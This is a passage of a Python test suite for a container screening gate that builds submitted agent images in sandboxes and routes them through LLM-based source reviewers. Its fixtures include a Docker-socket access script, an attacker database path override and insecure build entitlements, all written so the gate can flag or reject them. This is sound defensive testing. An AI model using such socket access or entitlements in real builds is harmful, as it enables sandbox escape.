            ok=True,
            risk_level="low",
            finding_digest="a" * 64,
            categories=("none",),
            clearance_certified=True,
            finding={
                "prompt_revision": "l3-sol-adversarial-critic-v3",
                "risk_level": "low",
                "confidence": 0.99,
                "categories": ["none"],
                "evidence": [],
            },
        )

    async def review(self, *_args: Any, **_kwargs: Any) -> SourceReviewObservation:
        self.l1_calls += 1
        raise AssertionError("a cleared static lead must not rerun L1")


class _AdjudicatedStaticLeadReviewer(_SafeStaticLeadReviewer):
    async def resolve_lead(
        self, *_args: Any, **_kwargs: Any
    ) -> SourceReviewObservation:
        self.resolve_calls += 1
        return SourceReviewObservation(
            ok=False,
            risk_level=None,
            finding_digest="b" * 64,
            categories=("cross_user_access",),
            failure_disposition="inconclusive",
            finding={
                "prompt_revision": "l3-sol-adversarial-critic-v3",
                "risk_level": "high",
                "confidence": 0.99,
                "categories": ["cross_user_access"],
                "evidence": [],
            },
            adjudication={
                "decision": "clear",
                "reason": "the observed lead is not reachable on the served path",
            },
        )


@pytest.mark.parametrize("policy_only", [False, True])
async def test_deferred_preflight_reason_survives_post_build_pass(
    make_config: Callable[..., ScreenerConfig], policy_only: bool
) -> None:
    tarball = _valid_tar(
        **{
            "Dockerfile": b"FROM scratch\nCOPY . .\nRUN ./scripts/local-only.sh\n",
            "scripts/local-only.sh": (
                b'path="/var/run/docker.sock"\nconnect_control_socket "$path"\n'
            ),
        }
    )

    class ExhaustedReviewer(_SafeStaticLeadReviewer):
        async def resolve_lead(
            self, *_args: Any, **_kwargs: Any
        ) -> SourceReviewObservation:
            return SourceReviewObservation(
                ok=False,
                risk_level=None,
                finding_digest=None,
                categories=(),
                error_code="source-review-step-budget-exhausted",
                failure_disposition="pass_inconclusive",
                review_audit={"stage": "l1", "steps_used": 20},
            )

    gate = _gate_with(make_config(), _ok_run([]), tarball=tarball)
    gate._source_reviewer = ExhaustedReviewer()  # type: ignore[assignment]

    async def post_build_pass(
        context: PolicyContext, **_kwargs: Any
    ) -> ScreeningDecision:
        return core_decision(
            ScreeningOutcome.PASS,
            code="health-ok",
            summary="image passed the health check",
            detail="",
            policy_version=context.policy_version,
        )

    gate._policy.evaluate = post_build_pass  # type: ignore[method-assign]
    async with gate._client:
        result = await _screen(
            gate, hashlib.sha256(tarball).hexdigest(), policy_only=policy_only
        )
    assert result.outcome == ScreeningOutcome.INCONCLUSIVE
    assert [item.code for item in result.evidence[:2]] == [
        "source-review-step-budget-exhausted",
        "health-ok",
    ]
    if not policy_only:
        assert result.evidence[-1].code == "seed-ack-invalid"
    assert result.reason_code == "source-review-step-budget-exhausted"


async def test_l3_cleared_static_lead_can_continue_to_build(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar(
        **{
            "Dockerfile": b"FROM scratch\nCOPY . .\nRUN ./scripts/local-only.sh\n",
            "scripts/local-only.sh": (
                b'path="/var/run/docker.sock"\nconnect_control_socket "$path"\n'
            ),
        }
    )
    calls: list[list[str]] = []
    reviewer = _SafeStaticLeadReviewer()
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    gate._source_reviewer = reviewer  # type: ignore[assignment]
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.PASS
    assert reviewer.resolve_calls == 1
    assert reviewer.l1_calls == 0
    assert any(call[:2] == ["buildx", "build"] for call in calls)


async def test_v13_uncertified_static_preflight_low_holds_before_build(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar(
        **{
            "Dockerfile": b"FROM scratch\nCOPY . .\nRUN ./scripts/local-only.sh\n",
            "scripts/local-only.sh": (
                b'path="/var/run/docker.sock"\nconnect_control_socket "$path"\n'
            ),
        }
    )
    calls: list[list[str]] = []

    class UncertifiedReviewer(_SafeStaticLeadReviewer):
        async def resolve_lead(
            self, *_args: Any, **_kwargs: Any
        ) -> SourceReviewObservation:
            cleared = await super().resolve_lead(*_args, **_kwargs)
            return SourceReviewObservation(
                **{**cleared.__dict__, "clearance_certified": False}
            )

    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    gate._source_reviewer = UncertifiedReviewer()  # type: ignore[assignment]
    async with gate._client:
        result = await _screen(
            gate, hashlib.sha256(tarball).hexdigest(), policy_version=13
        )
    assert result.outcome == ScreeningOutcome.QUARANTINE
    assert result.evidence[0].code == "source-review-clearance-unproven"
    assert not any(call[0] in {"build", "buildx"} for call in calls)


async def test_v13_l4_cleared_static_lead_continues_to_build(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    """A source L4 clear builds, then holds pending v13 verification."""
    tarball = _valid_tar(
        **{
            "Dockerfile": b"FROM scratch\nCOPY . .\nRUN ./scripts/local-only.sh\n",
            "scripts/local-only.sh": (
                b'path="/var/run/docker.sock"\nconnect_control_socket "$path"\n'
            ),
        }
    )
    calls: list[list[str]] = []
    reviewer = _AdjudicatedStaticLeadReviewer()
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    gate._policy = _review_engine()
    gate._source_reviewer = reviewer  # type: ignore[assignment]

    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.QUARANTINE
    assert result.adjudication is not None
    assert result.adjudication["decision"] == "clear"
    assert any(
        item.code == "source-review-awaiting-v13-verification"
        for item in result.evidence
    )
    assert result.reason_code == "source-review-awaiting-v13-verification"
    assert reviewer.resolve_calls == 1
    assert reviewer.l1_calls == 0
    assert any(call[:2] == ["buildx", "build"] for call in calls)


async def test_static_preflight_reports_source_review_before_build(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    """Platform renews ``building`` after these source-review stages."""
    tarball = _valid_tar(
        **{
            "Dockerfile": b"FROM scratch\nCOPY . .\nRUN ./scripts/local-only.sh\n",
            "scripts/local-only.sh": (
                b'path="/var/run/docker.sock"\nconnect_control_socket "$path"\n'
            ),
        }
    )

    class ProgressReportingReviewer(_SafeStaticLeadReviewer):
        async def resolve_lead(
            self, *args: Any, **kwargs: Any
        ) -> SourceReviewObservation:
            kwargs["progress"](9, 10)
            return await super().resolve_lead(*args, **kwargs)

    stages: list[str] = []
    gate = _gate_with(make_config(), _ok_run(), tarball=tarball)
    gate._source_reviewer = ProgressReportingReviewer()  # type: ignore[assignment]
    async with gate._client:
        result = await _screen(
            gate,
            hashlib.sha256(tarball).hexdigest(),
            progress=stages.append,
        )

    assert result.outcome == ScreeningOutcome.PASS
    assert stages.index("source_review_90") < stages.index("building")


async def test_reports_only_coarse_pipeline_stages(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    stages: list[str] = []
    gate = _gate_with(make_config(), _ok_run(), tarball=tarball)
    async with gate._client:
        result = await _screen(
            gate,
            hashlib.sha256(tarball).hexdigest(),
            progress=stages.append,
        )
    assert result.outcome == ScreeningOutcome.PASS
    assert stages == [
        "downloading",
        "validating",
        "building",
        "starting",
        "health_check",
        "validating",
    ]


class _StubReviewer:
    """Source-review stand-in that records lifecycle events."""

    def __init__(
        self,
        events: list[str],
        *,
        gate_event: asyncio.Event | None = None,
    ) -> None:
        self._events = events
        self._gate_event = gate_event
        self.cancelled = False

    async def review(self, *_args: Any, **_kwargs: Any) -> SourceReviewObservation:
        self._events.append("review_started")
        try:
            if self._gate_event is not None:
                await self._gate_event.wait()
        except asyncio.CancelledError:
            self.cancelled = True
            raise
        self._events.append("review_finished")
        return SourceReviewObservation(
            ok=True,
            risk_level="low",
            finding_digest=None,
            categories=("none",),
            clearance_certified=True,
        )


class _TransportSettlingReviewer(_StubReviewer):
    """A completed L1 ledger which requires a later L4 transport settlement."""

    def __init__(self, events: list[str]) -> None:
        super().__init__(events)
        self.settle_calls = 0

    async def review(self, *_args: Any, **_kwargs: Any) -> SourceReviewObservation:
        self._events.append("review_started")
        self._events.append("review_finished")
        return SourceReviewObservation(
            ok=True,
            risk_level="low",
            finding_digest="a" * 64,
            categories=("none",),
            clearance_certified=True,
            notes=(
                {
                    "kind": "observation",
                    "category": "none",
                    "path": "src/main.rs",
                    "line": 1,
                    "summary": "runtime path is model-backed",
                },
            ),
        )

    async def settle_oracle_transport_failure(
        self, observation: SourceReviewObservation, **_kwargs: Any
    ) -> SourceReviewObservation:
        self.settle_calls += 1
        return SourceReviewObservation(
            **{
                **observation.__dict__,
                "adjudication": {
                    "decision": "clear",
                    "reason": "retained notes do not prove a source breach",
                    "model": "z-ai/glm-5.3-flash",
                    "prompt_revision": "adjudicator-v3-policy-v11",
                    "notes_considered": len(observation.notes),
                },
            }
        )


def _review_engine() -> PolicyEngine:
    return PolicyEngine(
        PolicyManifest(
            rotation_id="overlap-test",
            module_specs=({"kind": "agentic_source_review"},),
        ),
        (AgenticSourceReviewModule(module_id="luna-source-review"),),
    )


async def test_source_review_starts_only_after_build_and_health(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    """Broken build/runtime work must not consume general review capacity."""
    events: list[str] = []

    async def run(args: list[str], *, stdin: Any = None, **_: Any) -> tuple[int, str]:
        if args[:2] == ["buildx", "build"]:
            if stdin is not None:
                stdin.read()
            events.append("build_finished")
            _write_iidfile(args)
        if args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 0, "sha256:" + "34" * 32
        return 0, ""

    tarball = _valid_tar()
    gate = _gate_with(make_config(), run, tarball=tarball)
    gate._policy = _review_engine()
    gate._source_reviewer = _StubReviewer(events)  # type: ignore[assignment]
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.PASS
    assert events.index("build_finished") < events.index("review_started")
    assert events[-1] == "review_finished"


class _ReceiptRecordingReviewer(_SafeStaticLeadReviewer):
    """Records the claim receipt time each review entry point receives."""

    def __init__(self) -> None:
        super().__init__()
        self.received_at: list[object] = []

    async def resolve_lead(self, *args: Any, **kwargs: Any) -> SourceReviewObservation:
        self.received_at.append(kwargs.get("scored_runtime_evidence_received_at"))
        return await super().resolve_lead(*args, **kwargs)

    async def review(self, *_args: Any, **kwargs: Any) -> SourceReviewObservation:
        self.received_at.append(kwargs.get("scored_runtime_evidence_received_at"))
        return SourceReviewObservation(
            ok=True,
            risk_level="low",
            finding_digest=None,
            categories=("none",),
            clearance_certified=True,
        )


@pytest.mark.parametrize("static_lead", [True, False], ids=["preflight", "post-build"])
async def test_every_review_entry_point_receives_the_claim_receipt_time(
    make_config: Callable[..., ScreenerConfig], static_lead: bool
) -> None:
    tarball = (
        _valid_tar(
            **{
                "Dockerfile": b"FROM scratch\nCOPY . .\nRUN ./scripts/local-only.sh\n",
                "scripts/local-only.sh": (
                    b'path="/var/run/docker.sock"\nconnect_control_socket "$path"\n'
                ),
            }
        )
        if static_lead
        else _valid_tar()
    )
    reviewer = _ReceiptRecordingReviewer()
    gate = _gate_with(make_config(), _ok_run(), tarball=tarball)
    gate._policy = _review_engine()
    gate._source_reviewer = reviewer  # type: ignore[assignment]

    async with gate._client:
        result = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=12,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
            scored_runtime_evidence_received_at=1_800_000_000,
        )

    assert result.outcome == ScreeningOutcome.PASS
    assert reviewer.received_at == [1_800_000_000]
    assert reviewer.resolve_calls == (1 if static_lead else 0)


@pytest.mark.parametrize(
    ("lease_attached", "bench_version"), [(True, 13), (False, 13), (False, 12)]
)
async def test_slow_build_does_not_age_out_a_receipt_fresh_v13_lease(
    make_config: Callable[..., ScreenerConfig],
    monkeypatch: pytest.MonkeyPatch,
    lease_attached: bool,
    bench_version: int,
) -> None:
    """Build time counts from the claim, not against the signed lease window.

    A V13 arrival Platform could not attach a lease to is retryable fleet
    infrastructure. Any other arrival without one keeps the inconclusive hold,
    so a per-agent cause never loops through the infrastructure retry.
    """
    received_at = 1_800_000_000
    clock = [float(received_at)]
    monkeypatch.setattr(gate_module.time, "time", lambda: clock[0])
    revision = "a" * 40
    keys = ("DITTOBENCH_MODEL",)
    tarball = _valid_tar()
    sha256 = hashlib.sha256(tarball).hexdigest()
    lease = ScoredRuntimeEvidenceLease(
        attempt_id=_ATTEMPT,
        artifact_sha256=sha256,
        policy_version=13,
        bench_version=13,
        scorer_source_revision=revision,
        release_descriptor_digest="sha256:" + "b" * 64,
        scorer_image_digest="sha256:" + "c" * 64,
        scorer_env_sha256=hashlib.sha256(
            ("scored-runtime-env-v1\n13\n" + revision + "\n" + "\n".join(keys)).encode()
        ).hexdigest(),
        injected_keys=keys,
        validator_count=3,
        observed_at=received_at - 10,
    )
    reviewed: list[str] = []

    class L1:
        async def review(self, *_args: Any, **_kwargs: Any) -> SourceReviewObservation:
            reviewed.append("l1")
            return SourceReviewObservation(
                ok=True,
                risk_level="low",
                finding_digest=None,
                categories=("none",),
                clearance_certified=True,
            )

    class L2:
        _require_signed_runtime_lease = False
        _l3_enabled = False
        _signed_runtime_lease_max_age_seconds = 300
        _model = "openai/gpt-6-sol"
        _max_steps = 1
        _max_input_tokens = 1
        _max_output_tokens = 1
        _max_cost_usd = 1.0
        _timeout_seconds = 60.0

        async def review(self, *_args: Any, **_kwargs: Any) -> L2RunResult:
            reviewed.append("l2")
            return L2RunResult(
                SourceReviewObservation(
                    ok=True,
                    risk_level="low",
                    finding_digest=None,
                    categories=("none",),
                    clearance_certified=True,
                ),
                (),
                (),
                (),
                L2Usage(),
                False,
            )

    ok_run = _ok_run()

    async def slow_build(args: list[str], **kwargs: Any) -> tuple[int, str]:
        if args[:2] == ["buildx", "build"]:
            clock[0] += 400
        return await ok_run(args, **kwargs)

    gate = _gate_with(make_config(), slow_build, tarball=tarball)
    gate._policy = _review_engine()
    gate._source_reviewer = LayeredSourceReviewAgent(
        l1=L1(),  # type: ignore[arg-type]
        l2=L2(),  # type: ignore[arg-type]
        mode="enforce",
    )

    async with gate._client:
        result = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=bench_version,
            miner_hotkey=_MINER,
            sha256=sha256,
            download_url=_URL,
            policy_version=13,
            scored_runtime_evidence=lease if lease_attached else None,
            scored_runtime_evidence_received_at=received_at,
        )

    assert clock[0] >= received_at + 400
    held = [
        item.code
        for item in result.evidence
        if item.code == "l2-runtime-evidence-unavailable"
    ]
    if lease_attached:
        assert reviewed == ["l1", "l2"]
        assert result.outcome != ScreeningOutcome.INCONCLUSIVE
        assert held == []
    elif bench_version == 13:
        assert reviewed == []
        assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
        assert held == ["l2-runtime-evidence-unavailable"]
    else:
        # Exactly the pre-existing inconclusive hold, which parks the agent.
        assert reviewed == []
        assert result.outcome == ScreeningOutcome.INCONCLUSIVE
        assert "source-review-inconclusive" in {item.code for item in result.evidence}


async def test_policy_only_rescreen_starts_source_review_without_runtime(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    """A retained-image rescreen has no health phase to create its L1 task."""
    events: list[str] = []
    docker_calls: list[list[str]] = []
    tarball = _valid_tar()
    gate = _gate_with(make_config(), _ok_run(docker_calls), tarball=tarball)
    gate._policy = _review_engine()
    gate._source_reviewer = _StubReviewer(events)  # type: ignore[assignment]

    async with gate._client:
        result = await _screen(
            gate,
            hashlib.sha256(tarball).hexdigest(),
            policy_only=True,
        )

    assert result.outcome == ScreeningOutcome.PASS
    assert events == ["review_started", "review_finished"]
    assert not any(
        call[0] in {"build", "buildx", "run", "exec"} for call in docker_calls
    )


async def test_source_only_fixture_builds_and_reviews_without_serving(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    events: list[str] = []
    docker_calls: list[list[str]] = []
    built_images: list[str] = []
    tarball = _valid_tar()
    gate = _gate_with(make_config(), _ok_run(docker_calls), tarball=tarball)
    gate._policy = _review_engine()
    gate._source_reviewer = _StubReviewer(events)  # type: ignore[assignment]

    async with gate._client:
        result = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=13,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
            policy_version=13,
            execution_namespace=uuid4(),
            source_only_build=True,
            record_built_image=built_images.append,
        )

    assert result.outcome == ScreeningOutcome.PASS
    assert events == ["review_started", "review_finished"]
    assert built_images == ["sha256:" + "34" * 32]
    assert any(call[:2] == ["buildx", "build"] for call in docker_calls)
    assert not any(
        call[0] in {"create", "run", "start", "exec"} for call in docker_calls
    )


@pytest.mark.parametrize(
    ("policy_version", "expected", "settle_calls"),
    [
        (12, ScreeningOutcome.PASS, 0),
        (13, ScreeningOutcome.PASS, 0),
    ],
)
async def test_unrequested_oracle_transport_cannot_block_source_certificate(
    make_config: Callable[..., ScreenerConfig],
    policy_version: int,
    expected: ScreeningOutcome,
    settle_calls: int,
) -> None:
    """The built-in source profile does not depend on a runtime oracle."""
    events: list[str] = []
    tarball = _valid_tar()
    gate = _gate_with(make_config(), _ok_run(), tarball=tarball)
    gate._policy = load_policy_engine(None)
    reviewer = _TransportSettlingReviewer(events)
    gate._source_reviewer = reviewer  # type: ignore[assignment]

    async def no_response(_container: str, url: str, **_kwargs: Any) -> tuple[int, str]:
        if url.endswith("/health"):
            return 0, ""
        return 24, "transport request failed"

    gate._request_from_sidecar = no_response  # type: ignore[method-assign]
    async with gate._client:
        result = await _screen(
            gate,
            hashlib.sha256(tarball).hexdigest(),
            policy_version=policy_version,
        )

    assert result.outcome == expected
    assert result.policy_version == policy_version
    assert reviewer.settle_calls == settle_calls
    assert result.adjudication is None
    assert not any(
        evidence.code == "challenge-transport-failure" for evidence in result.evidence
    )


async def test_legacy_transport_settlement_preserves_the_court_reason(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    gate = _gate_with(make_config(), _ok_run(), tarball=tarball)
    gate._policy = PolicyEngine(
        PolicyManifest(
            rotation_id="legacy-court-settlement",
            module_specs=(
                {"kind": "agentic_source_review"},
                {"kind": "behavioral_oracle"},
            ),
        ),
        (
            AgenticSourceReviewModule(module_id="source-review"),
            BehavioralOracleModule(module_id="oracle"),
        ),
    )
    reviewer = _TransportSettlingReviewer([])
    gate._source_reviewer = reviewer  # type: ignore[assignment]

    async def no_response(_container: str, url: str, **_kwargs: Any) -> tuple[int, str]:
        if url.endswith("/health"):
            return 0, ""
        return 24, "transport request failed"

    gate._request_from_sidecar = no_response  # type: ignore[method-assign]
    async with gate._client:
        result = await _screen(
            gate, hashlib.sha256(tarball).hexdigest(), policy_version=12
        )
    assert result.outcome == ScreeningOutcome.PASS
    assert reviewer.settle_calls == 1
    assert result.adjudication is not None
    assert result.reason_code == "source-review-adjudicated"
    assert "challenge-transport-failure" in [item.code for item in result.evidence]


async def test_source_review_is_not_started_when_the_build_fails(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    events: list[str] = []
    reviewer = _StubReviewer(events)

    async def run(args: list[str], *, stdin: Any = None, **_: Any) -> tuple[int, str]:
        if args[:2] == ["buildx", "build"]:
            if stdin is not None:
                stdin.read()
            return 1, "error[E0308]: mismatched types"
        return 0, ""

    tarball = _valid_tar()
    gate = _gate_with(make_config(), run, tarball=tarball)
    gate._policy = _review_engine()
    gate._source_reviewer = reviewer  # type: ignore[assignment]
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert events == []
    assert reviewer.cancelled is False


async def test_progress_callback_failure_does_not_change_screening(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    gate = _gate_with(make_config(), _ok_run(), tarball=tarball)

    def fail_progress(_stage: str) -> None:
        raise RuntimeError("telemetry unavailable")

    async with gate._client:
        result = await _screen(
            gate,
            hashlib.sha256(tarball).hexdigest(),
            progress=fail_progress,
        )
    assert result.outcome == ScreeningOutcome.PASS


def test_format_stage_timings_folds_transitions() -> None:
    history = [
        ("downloading", 0.0),
        ("validating", 1.0),
        ("building", 1.5),
        ("source_review_0", 211.5),
        ("source_review_50", 261.5),
        ("source_review_100", 311.5),
        ("validating", 351.5),
    ]
    formatted = _format_stage_timings(history, end=352.0)
    assert formatted == (
        "downloading_ms=1000 validating_ms=1000 building_ms=210000 "
        "source_review_ms=140000"
    )
    assert _format_stage_timings([], end=1.0) == ""


async def test_screen_logs_one_stage_timing_line(
    make_config: Callable[..., ScreenerConfig],
    caplog: pytest.LogCaptureFixture,
) -> None:
    tarball = _valid_tar()
    gate = _gate_with(make_config(), _ok_run(), tarball=tarball)
    with caplog.at_level(logging.INFO, logger="ditto_screener.gate"):
        async with gate._client:
            result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.PASS
    timing_lines = [
        record.getMessage()
        for record in caplog.records
        if record.getMessage().startswith("screen timing agent_id=")
    ]
    assert len(timing_lines) == 1
    (line,) = timing_lines
    for key in ("total_ms=", "teardown_ms=", "building_ms=", "health_check_ms="):
        assert key in line, line


async def test_fake_gateway_is_internal_and_resource_capped(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    config = make_config(
        smoke_env=(
            ("OPENROUTER_API_KEY", "dummy"),
            ("DITTOBENCH_DB", "/app/attacker.db"),
        )
    )
    gate = _gate_with(config, _ok_run(calls), tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.passed
    networks = [call for call in calls if call[:2] == ["network", "create"]]
    assert len(networks) == 1
    runtime_network = networks[0]
    assert runtime_network[-1].startswith("ditto-screen-")
    assert "--internal" in runtime_network
    build = next(call for call in calls if call[:2] == ["buildx", "build"])
    assert "--load" in build
    assert build[build.index("--network") + 1] == "default"
    assert {"--memory", "8g", "--memory-swap", "--cpu-quota", "--shm-size"} <= set(
        build
    )
    gateway = next(
        call
        for call in calls
        if call[0] == "run" and "DITTO_FAKE_GATEWAY_RESPONSE=" in " ".join(call)
    )
    assert {
        "--read-only",
        "--cap-drop",
        "NET_BIND_SERVICE",
        "no-new-privileges",
    } <= set(gateway)
    assert {"max-size=2m", "max-file=1", "compress=false"} <= set(gateway)
    harness = next(
        call for call in calls if call[0] == "run" and call[-1] == "sha256:" + "34" * 32
    )
    assert "DITTOBENCH_PROVIDER=platform" in harness
    assert (
        "DITTOBENCH_INFERENCE_BASE_URL=http://host.docker.internal:11435/v1" in harness
    )
    assert "CHUTES_BASE_URL=http://host.docker.internal:11435/v1" in harness
    assert "OPENAI_BASE_URL=http://host.docker.internal:11435/v1" in harness
    assert "OPENAI_API_BASE=http://host.docker.internal:11435/v1" in harness
    assert "OPENROUTER_BASE_URL=http://host.docker.internal:11435/v1" in harness
    assert "CHUTES_API_KEY=ticket" in harness
    assert "OPENAI_API_KEY=ticket" in harness
    assert "OPENROUTER_API_KEY=ticket" in harness
    assert "OLLAMA_BASE_URL=http://host.docker.internal:11434" in harness
    assert "openrouter.ai" in gateway
    assert "DITTO_FAKE_GATEWAY_TLS_CERT=/state/leaf.crt" in gateway
    ca_mount = next(
        harness[index + 1]
        for index, arg in enumerate(harness[:-1])
        if arg == "--mount"
        and "dst=/run/dittobench/openrouter-shim-ca.pem" in harness[index + 1]
    )
    assert ca_mount.startswith("type=bind,src=")
    assert ca_mount.endswith(",readonly")
    assert "SSL_CERT_FILE=/run/dittobench/openrouter-shim-ca.pem" in harness
    assert "fake-gateway" not in " ".join(harness)
    # The published envelope cap when Platform stamps none; never a stale 3g.
    assert {"--memory", "2048m", "--memory-swap", "--pids-limit", "512"} <= set(harness)
    assert {"--init", "--user", "65532:65532", "--read-only"} <= set(harness)
    assert {"--ipc", "none", "--log-driver", "local"} <= set(harness)
    assert {"max-size=8m", "max-file=1", "compress=false"} <= set(harness)
    assert {"--tmpfs", "/tmp:rw,noexec,nosuid,nodev,size=512m"} <= set(harness)
    assert {"--cpus", "2", "--ulimit", "nofile=1024:1024"} <= set(harness)
    assert {"--cap-drop", "ALL", "--security-opt", "no-new-privileges"} <= set(harness)
    assert harness.count("DITTOBENCH_DB=/tmp/dittobench.db") == 1
    assert "DITTOBENCH_DB=/app/attacker.db" not in harness
    assert "OPENROUTER_API_KEY=dummy" not in harness


def test_gateway_runtime_env_uses_one_broker_for_both_provider_selectors() -> None:
    primary = _gateway_runtime_env(
        provider="platform",
        chat_gateway="http://broker:11435",
        embed_gateway="http://broker:11434",
    )
    compatibility = _gateway_runtime_env(
        provider="chutes",
        chat_gateway="http://broker:11435",
        embed_gateway="http://broker:11434",
    )

    assert primary.keys() == compatibility.keys()
    assert primary["DITTOBENCH_PROVIDER"] == "platform"
    assert compatibility["DITTOBENCH_PROVIDER"] == "chutes"
    for key in (
        "DITTOBENCH_INFERENCE_BASE_URL",
        "CHUTES_BASE_URL",
        "OPENAI_BASE_URL",
        "OPENAI_API_BASE",
        "OPENROUTER_BASE_URL",
    ):
        assert primary[key] == compatibility[key] == "http://broker:11435/v1"
    for key in ("CHUTES_API_KEY", "OPENAI_API_KEY", "OPENROUTER_API_KEY"):
        assert primary[key] == compatibility[key] == "ticket"


async def test_unloaded_buildx_result_is_retryable_infrastructure(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []

    async def unloaded(
        args: list[str], *, stdin: Any = None, **_: Any
    ) -> tuple[int, str]:
        calls.append(args)
        if args[:2] == ["buildx", "build"] and stdin is not None:
            stdin.read()
            _write_iidfile(args)
            return 0, "build completed"
        if args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 1, "Error response from daemon: No such image"
        return 0, ""

    gate = _gate_with(make_config(), unloaded, tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    build = next(call for call in calls if call[:2] == ["buildx", "build"])
    assert "--load" in build
    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert result.evidence[-1].code == "docker-build-infrastructure"
    assert "No such image" in result.detail


async def test_lost_buildkit_session_is_retryable_infrastructure(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()

    async def session_lost(
        args: list[str], *, stdin: Any = None, **_: Any
    ) -> tuple[int, str]:
        if args[:2] == ["buildx", "build"] and stdin is not None:
            stdin.read()
            return 1, (
                "ERROR: failed to solve: rpc error: code = Unknown desc = no "
                "http response from session for qmxu3s09iqv12evun9jcoq2we"
            )
        return 0, ""

    gate = _gate_with(make_config(), session_lost, tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert result.evidence[-1].code == "docker-build-infrastructure"
    assert "no http response from session" in result.detail


async def test_build_uses_daemon_image_id_resolved_from_unique_tag(
    make_config: Callable[..., ScreenerConfig],
    tmp_path: Path,
) -> None:
    tarball = _valid_tar()
    tar_path = tmp_path / "agent.tar.gz"
    tar_path.write_bytes(tarball)
    calls: list[list[str]] = []
    build_result_id = "sha256:" + "12" * 32
    daemon_image_id = "sha256:" + "34" * 32

    async def run(args: list[str], *, stdin: Any = None, **_: Any) -> tuple[int, str]:
        calls.append(args)
        if args[:2] == ["buildx", "build"] and stdin is not None:
            stdin.read()
            Path(args[args.index("--iidfile") + 1]).write_text(build_result_id)
            return 0, "build completed"
        if args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            assert args[-1].startswith(f"ditto-screen/{_AGENT}-")
            return 0, daemon_image_id
        if args[:3] == ["image", "inspect", "--format"]:
            assert args[-1] == daemon_image_id
            return 0, ""
        return 0, ""

    gate = _gate_with(make_config(), run, tarball=tarball)
    ok, detail, image_id = await gate._build(
        tar_path=str(tar_path),
        tag=f"ditto-screen/{_AGENT}-{_ATTEMPT}:latest",
    )

    assert ok
    assert detail == ""
    assert image_id == daemon_image_id


async def test_sha_mismatch_is_deterministic_and_cleans_temp_file(
    make_config: Callable[..., ScreenerConfig],
    monkeypatch: Any,
    tmp_path: Path,
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    artifact_path = tmp_path / "failed-download.tar.gz"

    def mkstemp(*_: Any, **__: Any) -> tuple[int, str]:
        fd = os.open(artifact_path, os.O_CREAT | os.O_TRUNC | os.O_RDWR, 0o600)
        return fd, str(artifact_path)

    monkeypatch.setattr(tempfile, "mkstemp", mkstemp)
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    async with gate._client:
        result = await _screen(gate, "00" * 32)
    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert "sha256 mismatch" in result.detail
    assert not any(call[0] in {"build", "buildx"} for call in calls)
    assert not artifact_path.exists()


async def test_container_contract_failure_is_terminal_reject(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _make_tar({"solver.py": b"pass\n"})
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert result.detail.startswith(
        "error[SCR-CONTRACT-001]: Dockerfile is missing from the archive root"
    )
    assert "help:" in result.detail
    assert not any(call[0] in {"build", "buildx"} for call in calls)


@pytest.mark.parametrize("entitlement", ["--network=host", "--security=insecure"])
async def test_container_contract_rejects_insecure_build_entitlements(
    make_config: Callable[..., ScreenerConfig], entitlement: str
) -> None:
    tarball = _make_tar(
        {
            "Dockerfile": (
                f'FROM alpine\nRUN {entitlement} echo unsafe\nCMD ["/bin/sh"]\n'
            ).encode(),
            "app.sh": b"#!/bin/sh\n",
        }
    )
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    async with gate._client:
